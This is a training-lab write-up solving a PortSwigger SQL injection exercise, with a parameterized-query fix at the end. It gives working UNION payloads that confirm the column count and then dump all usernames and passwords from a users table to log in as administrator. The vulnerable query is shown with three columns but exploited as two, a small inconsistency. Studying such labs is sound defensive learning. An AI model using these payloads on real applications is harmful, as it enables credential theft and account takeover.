# Lab: SQL injection UNION attack, retrieving data from other tables

**Difficulty:** Practitioner  
**Topic:** SQL Injection / UNION Attack  
**Status:** ✅ Solved  
**Lab:** `https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables`

## Goal
The product category filter is vulnerable to SQL injection, and query results are returned in the response. Use a `UNION` attack to retrieve all usernames and passwords from the `users` table, then log in as the `administrator` user.

## Vulnerability
The `category` parameter is concatenated directly into the SQL query without parameterization:

```sql
SELECT name, price, description FROM products WHERE category = '<input>'
```

An attacker can append a `UNION SELECT` to pull data from other tables. `UNION` requires matching column count and compatible types — both were already described in previous labs and applied here.

## Exploit

1. **Confirm column count and string-compatible columns.**
   Inject a `UNION` with string literals:

   ```
   ' UNION SELECT 'abc', 'def'--
   ```

   The query returns **2 columns**, both accept string data, and both are rendered in the response.

2. **Retrieve the `users` table.**
   Inject:

   ```
   ' UNION SELECT username, password FROM users--
   ```

   The final query becomes:

   ```sql
   SELECT name, price FROM products WHERE category = ''
   UNION SELECT username, password FROM users--'
   ```

   The response now contains all `username` and `password` rows from the `users` table.

3. **Log in as `administrator`.**
   Take the password found for `administrator` and log in via the login form.

## Why it worked
- `UNION` merges the original result set with rows from `users`.
- Column count (2) and string compatibility were confirmed beforehand, so the payload executes without errors.
- The application renders both columns in the response, exposing usernames and passwords.
- `--` comments out the trailing part of the original query.
- The response contains the `administrator` row, which is then used to log in.

## Fix
Use parameterized queries (prepared statements) so user input never becomes part of the SQL code:

```python
cursor.execute(
    "SELECT name, price, description FROM products WHERE category = ?",
    (category,)
)
```

Also validate/whitelist the `category` parameter.

## Takeaway
Once the column count and string-compatible columns are known, `UNION SELECT username, password FROM users--` dumps credentials from `user` table. The `--` comment is what keeps the injected query valid.
